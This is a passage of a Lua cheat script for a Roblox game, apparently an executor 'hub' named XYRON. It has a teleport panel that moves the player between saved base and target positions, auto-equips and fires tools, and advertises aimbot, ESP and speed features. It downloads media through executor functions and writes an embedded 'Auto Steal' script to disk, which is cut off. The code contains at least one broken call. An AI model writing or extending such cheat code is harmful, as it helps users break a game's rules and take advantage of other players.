LocalPlayer1.CharacterAdded:Connect(function(character)
	task.wait(0.3)
	func50()

	if character then
		character.ChildAdded:Connect(function()
			task.wait(0.1)
			func50()
		end)
	end
end)

if LocalPlayer1.Character then
	LocalPlayer1.Character.ChildAdded:Connect(function()
		task.wait(0.1)
		func50()
	end)
end

if LocalPlayer1.Backpack then
	LocalPlayer1.Backpack.ChildAdded:Connect(function()
		task.wait(0.1)
		func50()
	end)
end

-- =========================================================
-- XYRON ALL GEARS | BASE / BRAINROT TELEPORT MODULE
-- Integrated from TP BASE ALL GEARS XYRON
-- =========================================================
do

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local Stats = game:GetService("Stats")
local RunService = game:GetService("RunService")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")
local camera = workspace.CurrentCamera

-- TP panel is attached to the shared XYRON ALL GEARS ScreenGui.
local gui = filthyHubInstaReset
if not gui or not gui.Parent then
    gui = PlayerGui:FindFirstChild("XYRON_ALL_GEARS")
end
if not gui then
    warn("XYRON ALL GEARS: main interface was not found; TP panel skipped.")
    return
end

local oldGui = gui:FindFirstChild("XYRON_TP_PANEL")
if oldGui then oldGui:Destroy() end

for _, v in pairs(workspace:GetChildren()) do
    if v:IsA("Part") and v.Name:match("TP_MARKER") then v:Destroy() end
end

local AutoPotion = false
local AutoPotionUsed = false

local PW, PH = 260, 290
local FULL_SIZE = UDim2.new(0, PW, 0, PH)
local MIN_SIZE = UDim2.new(0, PW, 0, 95)

local MainFrame = Instance.new("Frame", gui)
MainFrame.Name = "XYRON_TP_PANEL"
MainFrame.Size = FULL_SIZE
MainFrame.Position = UDim2.new(0.5, -PW/2, 0.5, 78)
MainFrame.BackgroundColor3 = Color3.fromRGB(12, 12, 12)
MainFrame.BorderSizePixel = 0
MainFrame.Active = true
MainFrame.ClipsDescendants = true
Instance.new("UICorner", MainFrame).CornerRadius = UDim.new(0, 16)
local tpShadow = Instance.new("Frame")
tpShadow.Name = "TPShadow"
tpShadow.Size = MainFrame.Size
tpShadow.Position = UDim2.new(
    MainFrame.Position.X.Scale, MainFrame.Position.X.Offset + 5,
    MainFrame.Position.Y.Scale, MainFrame.Position.Y.Offset + 6
)
tpShadow.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
tpShadow.BackgroundTransparency = 0.35
tpShadow.BorderSizePixel = 0
tpShadow.ZIndex = MainFrame.ZIndex - 1
tpShadow.Parent = gui
Instance.new("UICorner", tpShadow).CornerRadius = UDim.new(0, 16)


local dpSt = Instance.new("UIStroke", MainFrame)
dpSt.Color = Color3.fromRGB(175, 175, 175)
dpSt.Thickness = 1.4

local dragging, dragStart, startPos
MainFrame.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = MainFrame.Position
        local conn
        conn = input.Changed:Connect(function()
            if input.UserInputState == Enum.UserInputState.End then
                dragging = false
                conn:Disconnect()
            end
        end)
    end
end)

UserInputService.InputChanged:Connect(function(input)
    if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
        local delta = input.Position - dragStart
        MainFrame.Position = UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y
        )
    end
end)

local title = Instance.new("TextLabel")
title.Parent = MainFrame
title.Size = UDim2.new(0, 130, 0, 30)
title.Position = UDim2.new(0, 12, 0, 14)
title.BackgroundTransparency = 1
title.Text = "XYRON TP"
title.TextColor3 = Color3.new(1, 1, 1)
title.TextScaled = true
title.Font = Enum.Font.GothamBold

local pingLabel = Instance.new("TextLabel")
pingLabel.Parent = MainFrame
pingLabel.Size = UDim2.new(0, 65, 0, 20)
pingLabel.Position = UDim2.new(0, 150, 0, 18)
pingLabel.BackgroundTransparency = 1
pingLabel.Text = "Ping: ---"
pingLabel.TextColor3 = Color3.new(1, 1, 1)
pingLabel.TextScaled = false
pingLabel.TextSize = 12
pingLabel.Font = Enum.Font.GothamBold
pingLabel.TextXAlignment = Enum.TextXAlignment.Right

local function CreateButton(text, posY, color)
    local btn = Instance.new("TextButton")
    btn.Parent = MainFrame
    btn.Size = UDim2.new(0, 220, 0, 38)
    btn.Position = UDim2.new(0, 20, 0, posY)
    btn.BackgroundColor3 = color
    btn.BackgroundTransparency = 0.3
    btn.TextColor3 = Color3.new(1, 1, 1)
    btn.TextScaled = true
    btn.Font = Enum.Font.GothamSemibold
    btn.Text = text
    btn.AutoLocalize = false
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 10)
    Instance.new("UIStroke", btn).Color = Color3.fromRGB(255, 255, 255)
    return btn
end

local save1 = CreateButton("Base", 65, Color3.fromRGB(30, 30, 30))
local save2 = CreateButton("Brainrot", 113, Color3.fromRGB(30, 30, 30))
local autoPotionBtn = CreateButton("Auto Potion: OFF", 161, Color3.fromRGB(30, 30, 30))
local tpButton = CreateButton("TELEPORT", 209, Color3.fromRGB(50, 50, 50))

local hideBtn = Instance.new("TextButton")
hideBtn.Parent = MainFrame
hideBtn.Size = UDim2.new(0, 22, 0, 22)
hideBtn.Position = UDim2.new(0, 228, 0, 15)
hideBtn.Text = "v"
hideBtn.TextScaled = false
hideBtn.TextSize = 12
hideBtn.TextColor3 = Color3.new(1, 1, 1)
hideBtn.Font = Enum.Font.GothamBold
hideBtn.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
hideBtn.BackgroundTransparency = 0
hideBtn.AutoLocalize = false
Instance.new("UICorner", hideBtn).CornerRadius = UDim.new(0, 6)
Instance.new("UIStroke", hideBtn).Color = Color3.fromRGB(255, 255, 255)

local savesVisible = true
local shadowSync
shadowSync = RunService.RenderStepped:Connect(function()
    if not MainFrame.Parent or not tpShadow.Parent then
        if shadowSync then shadowSync:Disconnect() end
        return
    end
    tpShadow.Size = MainFrame.Size
    tpShadow.Position = UDim2.new(
        MainFrame.Position.X.Scale, MainFrame.Position.X.Offset + 5,
        MainFrame.Position.Y.Scale, MainFrame.Position.Y.Offset + 6
    )
end)
local function applyLayout()
    if savesVisible then
        MainFrame.Size = FULL_SIZE
        save1.Visible = true
        save2.Visible = true
        autoPotionBtn.Visible = true
    else
        MainFrame.Size = MIN_SIZE
        save1.Visible = false
        save2.Visible = false
        autoPotionBtn.Visible = false
    end
    tpButton.Position = savesVisible and UDim2.new(0,20,0,209) or UDim2.new(0,20,0,55)
end

hideBtn.MouseButton1Click:Connect(function()
    savesVisible = not savesVisible
    hideBtn.Text = savesVisible and "v" or "^"
    applyLayout()
end)

applyLayout()

task.spawn(function()
    while task.wait(0.3) do
        local ok, pingMs = pcall(function()
            return math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue() + 0.5)
        end)
        pingMs = ok and pingMs or 0
        pingLabel.Text = "Ping: " .. pingMs
        
        if pingMs < 60 then
            pingLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        elseif pingMs < 120 then
            pingLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
        else
            pingLabel.TextColor3 = Color3.fromRGB(150, 150, 150)
        end
    end
end)

local savedPositions = {}
local markers = {}
local saving = false
local teleporting = false

local function CreateMarker(index, position)
    if markers[index] then markers[index]:Destroy() end
    local part = Instance.new("Part")
    part.Name = "TP_MARKER_" .. index
    part.Shape = Enum.PartType.Ball
    part.Size = Vector3.new(2.5,2.5,2.5)
    part.Anchored = true
    part.CanCollide = false
    part.Material = Enum.Material.Neon
    part.Position = position
    part.Parent = workspace
    if index == 1 then
        part.Color = Color3.fromRGB(255, 255, 255)
    else
        part.Color = Color3.fromRGB(100, 100, 100)
    end
    
    local light = Instance.new("PointLight")
    light.Parent = part
    light.Brightness = 2
    light.Range = 10
    light.Color = part.Color
    markers[index] = part
end

local function SavePosition(index, button)
    if saving then return end
    saving = true
    local char = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
    local hrp = char:WaitForChild("HumanoidRootPart")
    savedPositions[index] = hrp.Position
    CreateMarker(index, hrp.Position)
    local msgs = {"Base guardada", "Brainrot guardado"}
    button.Text = msgs[index] or "Guardado"
    task.delay(2, function() 
        button.Text = (index == 1 and "Base") or "Brainrot"
    end)
    task.delay(0.2, function() saving = false end)
end

save1.MouseButton1Click:Connect(function() SavePosition(1, save1) end)
save2.MouseButton1Click:Connect(function() SavePosition(2, save2) end)

autoPotionBtn.MouseButton1Click:Connect(function()
    if AutoPotionUsed then
        autoPotionBtn.Text = "MUERE PARA REUSAR"
        task.wait(1.5)
        autoPotionBtn.Text = "USADO - MUERE PARA REUSAR"
        return
    end
    
    AutoPotion = not AutoPotion
    autoPotionBtn.Text = AutoPotion and "Auto Potion: ON" or "Auto Potion: OFF"
    autoPotionBtn.BackgroundColor3 = AutoPotion and Color3.fromRGB(50, 50, 50) or Color3.fromRGB(30, 30, 30)
    autoPotionBtn.BackgroundTransparency = 0.3
end)

local function EquipOnlyCarpet()
    local char = LocalPlayer.Character
    local backpack = LocalPlayer:FindFirstChild("Backpack")
    if not char or not backpack then return false end
    for _, tool in pairs(char:GetChildren()) do
        if tool:IsA("Tool") then tool.Parent = backpack end
    end
    for _, tool in pairs(backpack:GetChildren()) do
        if tool:IsA("Tool") and string.find(tool.Name:lower(), "carpet") then
            tool.Parent = char
            return true
        end
    end
    return false
end

local function SmoothTP(hrp, pos)
    if not hrp then return end
    hrp.AssemblyLinearVelocity = Vector3.zero
    hrp.AssemblyAngularVelocity = Vector3.zero
    local tween = TweenService:Create(hrp, TweenInfo.new(0.07, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {CFrame = CFrame.new(pos)})
    tween:Play()
    tween.Completed:Wait()
end

tpButton.MouseButton1Click:Connect(function()
    if teleporting then return end
    if not savedPositions[1] or not savedPositions[2] then return end

    teleporting = true
    task.spawn(function()
        local char = LocalPlayer.Character
        if not char then teleporting = false return end
        local hrp = char:WaitForChild("HumanoidRootPart")
        local hum = char:WaitForChild("Humanoid")
        
        EquipOnlyCarpet()
        task.wait(0.001)

        SmoothTP(hrp, savedPositions[1])
        task.wait(0.01)

        SmoothTP(hrp, savedPositions[2])

        if AutoPotion and not AutoPotionUsed then
            AutoPotionUsed = true
            autoPotionBtn.Text = "USADO"
            autoPotionBtn.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
            autoPotionBtn.BackgroundTransparency = 0.3
            
            task.wait(0.15)
            local backpack = LocalPlayer:FindFirstChild("Backpack")
            if backpack then
                for _, tool in pairs(char:GetChildren()) do
                    if tool:IsA("Tool") then tool.Parent = backpack end
                end
                task.wait(0.05)
                for _, tool in pairs(backpack:GetChildren()) do
                    if tool:IsA("Tool") then
                        local name = tool.Name:lower()
                        if name:find("giant") or name:find("huge") or name:find("gigant") then
                            tool.Parent = char
                            task.wait(0.03)
                            tool:Activate()
                            break
                        end
                    end
                end
            end
        end

        hrp.AssemblyLinearVelocity = Vector3.zero
        hrp.AssemblyAngularVelocity = Vector3.zero
        camera.CameraType = Enum.CameraType.Custom
        camera.CameraSubject = hum
        teleporting = false
    end)
end)

LocalPlayer.CharacterAdded:Connect(function(char)
    task.wait(1)
    AutoPotionUsed = false
    if AutoPotion then
        autoPotionBtn.Text = "Auto Potion: ON"
        autoPotionBtn.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
    else
        autoPotionBtn.Text = "Auto Potion: OFF"
        autoPotionBtn.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    end
    autoPotionBtn.BackgroundTransparency = 0.3
end)

task.spawn(function()
    local toggle = false
    while true do
        toggle = not toggle
        tpButton.BackgroundColor3 = toggle and Color3.fromRGB(60, 60, 60) or Color3.fromRGB(40, 40, 40)
        tpButton.BackgroundTransparency = 0.3
        task.wait(0.4)
    end
end)

print("XYRON ALL GEARS loaded!")
end

-- ===== XYRON ALL GEARS: APANHUB FEATURES INTEGRATION =====
--[[
XYRON — Full Menu
Tab 1 Player: Anti Gummy/Ragdoll/Paintball/Boogie + Speed 3-mode (ryx S2 loop)
+ Tool Aimbot + Drop Jump/Stand + Insta V1/V2 + TP Down keybinds
Tab 2 ESP: Player ESP + Tracker + Anti Lag (ryx logic)
Tab 3 Settings: Mobile 3-mode buttons, Lock/Unlock, shape Box/Round/Square,
per-button size +/-, Reset Mobile / Reset All
Close menu: nút − | Open: mini kéo được | NO keybind to open/close
]]

repeat task.wait() until game:IsLoaded()
local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local TS = game:GetService("TweenService")
local RS = game:GetService("RunService")
local Lighting = game:GetService("Lighting")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local LP = Players.LocalPlayer
if not LP then
	repeat task.wait() until Players.LocalPlayer
	LP = Players.LocalPlayer
end
local PlayerGui = LP:WaitForChild("PlayerGui", 30) or LP:FindFirstChild("PlayerGui") or game:GetService("CoreGui")

pcall(function()
	for _, n in ipairs({
"XYRONHubFullMenu", "XYRONHubFullMini", "XYRONHubModeBar", "XYRONHubActionButtons", "XYRONIntro", "XYRONHubIntro",
	}) do
local g = PlayerGui:FindFirstChild(n)
if g then g:Destroy() end
	end
end)


----------------------------------------------------------------
-- RYX HUB LOGO BACKGROUND (shared)
----------------------------------------------------------------
local RYX_LOGO_URL = "https://litter.catbox.moe/ms2jur.png"
local RYX_LOGO_FILE = "XYRON_Logo_BG.png"
local RYX_LOGO_ASSET = nil -- getcustomasset result or rbxassetid fallback

local function getRyxLogoAsset()
	if RYX_LOGO_ASSET and RYX_LOGO_ASSET ~= "" then
		return RYX_LOGO_ASSET
	end
	pcall(function()
		if isfile and isfile(RYX_LOGO_FILE) and getcustomasset then
			RYX_LOGO_ASSET = getcustomasset(RYX_LOGO_FILE)
		end
	end)
	if not RYX_LOGO_ASSET then
		local ok, data = pcall(function()
			return game:HttpGet(RYX_LOGO_URL)
		end)
		if ok and data and #data > 1000 then
			pcall(function()
				if writefile then writefile(RYX_LOGO_FILE, data) end
			end)
			pcall(function()
				if getcustomasset then
					RYX_LOGO_ASSET = getcustomasset(RYX_LOGO_FILE)
				end
			end)
		end
	end
	-- optional permanent override: set _G.XYRON_LOGO_ASSETID = "rbxassetid://123"
	if (not RYX_LOGO_ASSET) and type(_G.XYRON_LOGO_ASSETID) == "string" and #_G.XYRON_LOGO_ASSETID > 5 then
		RYX_LOGO_ASSET = _G.XYRON_LOGO_ASSETID
	end
	return RYX_LOGO_ASSET
end

-- Apply logo as ImageLabel background on any Frame (behind content)
local function applyRyxLogoBg(parent, transparency)
	if not parent then return nil end
	transparency = tonumber(transparency)
	if transparency == nil then transparency = 0.40 end
	local asset = getRyxLogoAsset()
	if not asset then return nil end
	local old = parent:FindFirstChild("XYRONLogoBg")
	if old then old:Destroy() end
	local bg = Instance.new("ImageLabel")
	bg.Name = "XYRONLogoBg"
	bg.Size = UDim2.fromScale(1, 1)
	bg.Position = UDim2.fromScale(0, 0)
	bg.BackgroundTransparency = 1
	bg.Image = asset
	bg.ImageTransparency = transparency
	bg.ScaleType = Enum.ScaleType.Crop
	bg.ZIndex = 0
	bg.Active = false
	bg.Selectable = false
	bg.Parent = parent
	pcall(function()
		local c = Instance.new("UICorner")
		local existing = parent:FaindFirstChildOfClass("UICorner")
		if existing then
			c.CornerRadius = existing.CornerRadius
		else
			c.CornerRadius = UDim.new(0, 12)
		end
		c.Parent = bg
	end)
	return bg
end
_G.getRyxLogoAsset = getRyxLogoAsset
_G.applyRyxLogoBg = applyRyxLogoBg
-- preload in background
task.spawn(function()
	pcall(getRyxLogoAsset)
end)

----------------------------------------------------------------
-- XYRON.CC INTRO (red/black/white, music + skip)
----------------------------------------------------------------
do
	local TweenService = TS
	local SoundService = game:GetService("SoundService")
	--============================================================
	-- INTRO SETTINGS
	--============================================================

	local MUSIC_URL = "https://files.catbox.moe/qhpfe5.mp3"
	local MUSIC_FILE = "ShadowVS_Music.mp3"
	local MUSIC_VOLUME = 0.75
	local BPM = 100
	local BEAT = 60 / BPM
	local BACKGROUND_ID = "rbxassetid://77503307528071"
	-- Prefer RYX HUB logo as intro background
	pcall(function()
		local a = getRyxLogoAsset and getRyxLogoAsset()
		if a and a ~= "" then BACKGROUND_ID = a end
	end)

	--============================================================
	-- INTRO STATE
	--============================================================

	local introActive = true
	local introFinished = false
	local introSound = nil
	local introGui = nil

	--============================================================
	-- SHOW INTRO FIRST
	--============================================================

	local function createIntro()
	    -- Clean old intro
	    for _, name in ipairs({"XYRONIntro"}) do
	        local old = PlayerGui:FindFirstChild(name)
	        if old then old:Destroy() end
	    end

	    introGui = Instance.new("ScreenGui")
	    introGui.Name = "XYRONIntro"
	    introGui.IgnoreGuiInset = true
	    introGui.ResetOnSpawn = false
	    introGui.DisplayOrder = 999999
	    introGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	    introGui.Parent = PlayerGui

	    -- Background (Black)
	    local background = Instance.new("Frame", introGui)
	    background.Size = UDim2.fromScale(1, 1)
	    background.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	    background.BorderSizePixel = 0
	    background.ClipsDescendants = true

	    -- Background Image
	    local bgImage = Instance.new("ImageLabel", background)
	    bgImage.AnchorPoint = Vector2.new(0.5, 0.5)
	    bgImage.Position = UDim2.fromScale(0.5, 0.5)
	    bgImage.Size = UDim2.fromScale(1.08, 1.08)
	    bgImage.BackgroundTransparency = 1
	    bgImage.Image = BACKGROUND_ID
	    bgImage.ImageTransparency = 1
	    bgImage.ScaleType = Enum.ScaleType.Crop
	    bgImage.ZIndex = 1

	    -- Dark Overlay
	    local dark = Instance.new("Frame", background)
	    dark.Size = UDim2.fromScale(1, 1)
	    dark.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	    dark.BackgroundTransparency = 0.35
	    dark.BorderSizePixel = 0
	    dark.ZIndex = 2

	    -- Skip Button
	    local skip = Instance.new("TextButton", introGui)
	    skip.AnchorPoint = Vector2.new(1, 0)
	    skip.Position = UDim2.new(1, -14, 0, 14)
	    skip.Size = UDim2.fromOffset(105, 36)
	    skip.BackgroundColor3 = Color3.fromRGB(19, 19, 19)
	    skip.BackgroundTransparency = 0.15
	    skip.BorderSizePixel = 0
	    skip.Text = "SKIP INTRO"
	    skip.TextColor3 = Color3.fromRGB(255, 255, 255)
	    skip.TextSize = 12
	    skip.Font = Enum.Font.GothamBold
	    skip.AutoButtonColor = false
	    skip.ZIndex = 500

	    local skipCorner = Instance.new("UICorner", skip)
	    skipCorner.CornerRadius = UDim.new(0, 7)

	    local skipStroke = Instance.new("UIStroke", skip)
	    skipStroke.Color = Color3.fromRGB(237, 237, 237)
	    skipStroke.Transparency = 0.5
	    skipStroke.Thickness = 1

	    -- Flash (Red)
	    local flash = Instance.new("Frame", introGui)
	    flash.Size = UDim2.fromScale(1, 1)
	    flash.BackgroundColor3 = Color3.fromRGB(237, 237, 237)
	    flash.BackgroundTransparency = 1
	    flash.BorderSizePixel = 0
	    flash.ZIndex = 400

	    -- Main Title - "XYRON" (RED)
	    local introTitle = Instance.new("TextLabel", background)
	    introTitle.AnchorPoint = Vector2.new(0.5, 0.5)
	    introTitle.Position = UDim2.fromScale(0.5, 0.47)
	    introTitle.Size = UDim2.fromScale(1.1, 0.22)
	    introTitle.BackgroundTransparency = 1
	    introTitle.Text = "XYRON"
	    introTitle.TextColor3 = Color3.fromRGB(237, 237, 237)
	    introTitle.TextTransparency = 1
	    introTitle.TextScaled = true
	    introTitle.Font = Enum.Font.GothamBlack
	    introTitle.ZIndex = 20

	    local titleStroke = Instance.new("UIStroke", introTitle)
	    titleStroke.Color = Color3.fromRGB(0, 0, 0)
	    titleStroke.Thickness = 3
	    titleStroke.Transparency = 1

	    -- Subtitle - "cc" (WHITE)
	    local introSubtitle = Instance.new("TextLabel", background)
	    introSubtitle.AnchorPoint = Vector2.new(0.5, 0.5)
	    introSubtitle.Position = UDim2.fromScale(0.5, 0.57)
	    introSubtitle.Size = UDim2.fromScale(0.4, 0.08)
	    introSubtitle.BackgroundTransparency = 1
	    introSubtitle.Text = "cc"
	    introSubtitle.TextColor3 = Color3.fromRGB(255, 255, 255)
	    introSubtitle.TextTransparency = 1
	    introSubtitle.TextScaled = true
	    introSubtitle.Font = Enum.Font.GothamBold
	    introSubtitle.ZIndex = 20

	    -- Red Accent Line
	    local accentLine = Instance.new("Frame", background)
	    accentLine.AnchorPoint = Vector2.new(0.5, 0.5)
	    accentLine.Position = UDim2.fromScale(0.5, 0.52)
	    accentLine.Size = UDim2.fromScale(0, 0.003)
	    accentLine.BackgroundColor3 = Color3.fromRGB(237, 237, 237)
	    accentLine.BackgroundTransparency = 1
	    accentLine.BorderSizePixel = 0
	    accentLine.ZIndex = 15

	    -- Music Loader
	    local function loadMusic()
	        local asset
	        pcall(function()
	            if isfile and isfile(MUSIC_FILE) then
	                asset = getcustomasset(MUSIC_FILE)
	            end
	        end)
	        if not asset then
	            local success, data = pcall(function()
	                return game:HttpGet(MUSIC_URL)
	            end)
	            if success and data and #data > 1000 then
	                pcall(function()
	                    writefile(MUSIC_FILE, data)
	                end)
	                pcall(function()
	                    asset = getcustomasset(MUSIC_FILE)
	                end)
	            end
	        end
	        return asset
	    end

	    -- Play Music
	    task.spawn(function()
	        local asset = loadMusic()
	        if not asset or not introActive then return end
	        introSound = Instance.new("Sound")
	        introSound.Name = "XYRONIntroMusic"
	        introSound.SoundId = asset
	        introSound.Volume = MUSIC_VOLUME
	        introSound.Looped = false
	        introSound.Parent = SoundService
	        pcall(function() introSound:Play() end)
	    end)

	    -- Finish Intro
	    local function finishIntro()
	        if introFinished then return end
	        introFinished = true
	        introActive = false
       
	        if introSound then
	            pcall(function()
	                TweenService:Create(introSound, TweenInfo.new(0.35), { Volume = 0 }):Play()
	            end)
	            task.delay(0.4, function()
	                pcall(function()
	                    introSound:Stop()
	                    introSound:Destroy()
	                end)
	            end)
	        end
       
	        pcall(function() introGui:Destroy() end)
	    end

	    -- Skip
	    skip.MouseButton1Click:Connect(finishIntro)

	    -- Skip Hover
	    skip.MouseEnter:Connect(function()
	        TweenService:Create(skip, TweenInfo.new(0.12), {
	            BackgroundColor3 = Color3.fromRGB(56, 56, 56)
	        }):Play()
	    end)
	    skip.MouseLeave:Connect(function()
	        TweenService:Create(skip, TweenInfo.new(0.12), {
	            BackgroundColor3 = Color3.fromRGB(19, 19, 19)
	        }):Play()
	    end)

	    -- Background Image Fade In
	    TweenService:Create(bgImage, TweenInfo.new(1.1, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
	        ImageTransparency = 0
	    }):Play()

	    -- Slow Zoom
	    TweenService:Create(bgImage, TweenInfo.new(18, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
	        Size = UDim2.fromScale(1.18, 1.18)
	    }):Play()

	    -- Beat Flash (Red)
	    task.spawn(function()
	        while introActive and introGui.Parent do
	            flash.BackgroundTransparency = 0.75
	            TweenService:Create(flash, TweenInfo.new(0.12, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
	                BackgroundTransparency = 1
	            }):Play()
	            task.wait(BEAT)
	        end
	    end)

	    -- Title
	    task.wait(1.5)
	    if not introActive then return end

	    TweenService:Create(introTitle, TweenInfo.new(0.7, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
	        Size = UDim2.fromScale(0.9, 0.18),
	        TextTransparency = 0
	    }):Play()

	    TweenService:Create(titleStroke, TweenInfo.new(0.5), {
	        Transparency = 0
	    }):Play()

	    TweenService:Create(accentLine, TweenInfo.new(0.6, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
	        Size = UDim2.fromScale(0.3, 0.003),
	        BackgroundTransparency = 0
	    }):Play()

	    -- Title Shake
	    task.wait(1)
	    for i = 1, 18 do
	        if not introActive then return end
	        introTitle.Position = UDim2.fromScale(
	            0.5 + math.random(-8, 8) / 1000,
	            0.47 + math.random(-8, 8) / 1000
	        )
	        task.wait(0.025)
	    end
	    introTitle.Position = UDim2.fromScale(0.5, 0.47)

	    -- Subtitle
	    TweenService:Create(introSubtitle, TweenInfo.new(0.6, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
	        TextTransparency = 0
	    }):Play()

	    -- Hold
	    task.wait(7)
	    if not introActive then return end

	    -- Final Beat Flashes
	    for i = 1, 14 do
	        if not introActive then return end
	        flash.BackgroundTransparency = 0
	        task.wait(0.025)
	        flash.BackgroundTransparency = 1
	        task.wait(0.065)
	    end

	    -- Extra Hold
	    task.wait(2)
	    if not introActive then return end

	    -- Title Fade
	    TweenService:Create(introTitle, TweenInfo.new(1.2, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
	        TextTransparency = 1
	    }):Play()
	    TweenService:Create(introSubtitle, TweenInfo.new(1, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
	        TextTransparency = 1
	    }):Play()
	    TweenService:Create(titleStroke, TweenInfo.new(1), {
	        Transparency = 1
	    }):Play()
	    TweenService:Create(accentLine, TweenInfo.new(0.8, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
	        BackgroundTransparency = 1
	    }):Play()

	    -- Image Fade
	    TweenService:Create(bgImage, TweenInfo.new(1.5, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
	        ImageTransparency = 1
	    }):Play()
	    TweenService:Create(dark, TweenInfo.new(1.5), {
	        BackgroundTransparency = 1
	    }):Play()

	    -- Music Fade
	    if introSound and introSound.Parent then
	        TweenService:Create(introSound, TweenInfo.new(1.5, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
	            Volume = 0
	        }):Play()
	    end

	    -- Final Black Fade
	    local finalFade = Instance.new("Frame", introGui)
	    finalFade.Size = UDim2.fromScale(1, 1)
	    finalFade.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	    finalFade.BackgroundTransparency = 1
	    finalFade.BorderSizePixel = 0
	    finalFade.ZIndex = 1000

	    TweenService:Create(finalFade, TweenInfo.new(1.5, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
	        BackgroundTransparency = 0
	    }):Play()

	    task.wait(1.6)
	    finishIntro()
	end

	--============================================================
	-- START INTRO
	--============================================================

	task.spawn(function()
		pcall(createIntro)
	end)
end


----------------------------------------------------------------
-- COLORS / STATE
----------------------------------------------------------------
local C = {
	-- Empire-style palette
	bg = Color3.fromRGB(12, 12, 12), bg2 = Color3.fromRGB(18, 18, 18),
	card = Color3.fromRGB(25, 25, 25), stroke = Color3.fromRGB(74, 74, 74),
	accent = Color3.fromRGB(191, 191, 191), text = Color3.fromRGB(255, 255, 255),
	textDim = Color3.fromRGB(156, 156, 156), on = Color3.fromRGB(178, 178, 178),
	off = Color3.fromRGB(41, 41, 41), box = Color3.fromRGB(33, 33, 33),
	danger = Color3.fromRGB(195, 195, 195),
	modeOnBg = Color3.fromRGB(191, 191, 191), modeOnTxt = Color3.fromRGB(255, 255, 255),
	modeOffBg = Color3.fromRGB(255, 255, 255), modeOffTxt = Color3.fromRGB(25, 25, 25),
	btnOn = Color3.fromRGB(168, 168, 168), -- xanh khi ON (Empire style)
	btnOff = Color3.fromRGB(16, 16, 16),
}


-- Auto-write ryx Auto Steal for loadstring
pcall(function()
	if writefile then
writefile("XYRON_Auto_Steal_Embedded.lua", [==[--[[
Auto Steal — full XYRON logic V1 / Semi V1-V2 / V3
]]
if _G.__ryxAutoStealRunning then
	pcall(function()
-- allow re-exec
	end)
end
_G.__ryxAutoStealRunning = true

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")

local LP = Players.LocalPlayer
local PlayerGui = LP:WaitForChild("PlayerGui")

-- Shared state (must match XYRON names used in steal logic)
autoStealEnabled = false
selectedStealMode = "Normal"
autoStealRadius = 60
autoStealV1PausePercent = 75
autoStealV2Version = "V1"
_G.AceStealRadii = _G.AceStealRadii or { Normal = 60, Semi = 9, V3 = 60 }
_G.AceStealBarProgress = 0
_G.PulseAutoRadiusEnabled = false

local function saveAceConfig() end
setAutoStealVisual = nil

-- Minimal StealBar (progress only, no floating bar)
do
	local StealBar = {}
	function StealBar.SetProgress(p)
_G.AceStealBarProgress = math.clamp(tonumber(p) or 0, 0, 1)
	end
	function StealBar.Reset()
_G.AceStealBarProgress = 0
	end
	function StealBar.SetState(state)
if tostring(state) == "SUCCESS" then
_G.AceStealBarProgress = 1
end
	end
	_G.StealBar = StealBar
end


-- AUTO STEAL — Normal/V1 = Galaxy Auto Steal V1 (hold → 75% → trigger)
-- ============================================================
-- ============================================================
-- AUTO STEAL — Normal/V1 = Pulse Normal V2 FULL logic
-- (thay Galaxy Auto Steal V1: radius hold + pause 75% + close-range finish)
-- ============================================================
_G.__AceSetupNormalAutoSteal = function()
_G.AceNormalSteal = _G.AceNormalSteal or {}
local A = _G.AceNormalSteal
if A.conn then
pcall(function()
A.conn:Disconnect()
end)
A.conn = nil
end
if A.progressConn then
pcall(function()
A.progressConn:Disconnect()
end)
A.progressConn = nil
end
A.enabled = false
A.isStealing = false
A.stealStartTime = 0
A.paused = false
A.pauseStarted = nil
A.pausedDuration = 0
A.data = A.data or {}
A.duration = 2.0
A.radius = tonumber(autoStealRadius) or 62
local function barSet(p, label)
pcall(function()
if _G.StealBar then
_G.StealBar.SetState(label or "STEALING")
_G.StealBar.SetProgress(math.clamp(tonumber(p) or 0, 0, 1))
end
end)
end
local function barReset()
pcall(function()
if _G.StealBar then
_G.StealBar.Reset()
end
end)
end
local function getDetectedPlayerSpeed()
local char = LP.Character
local root = char and char:FindFirstChild("HumanoidRootPart")
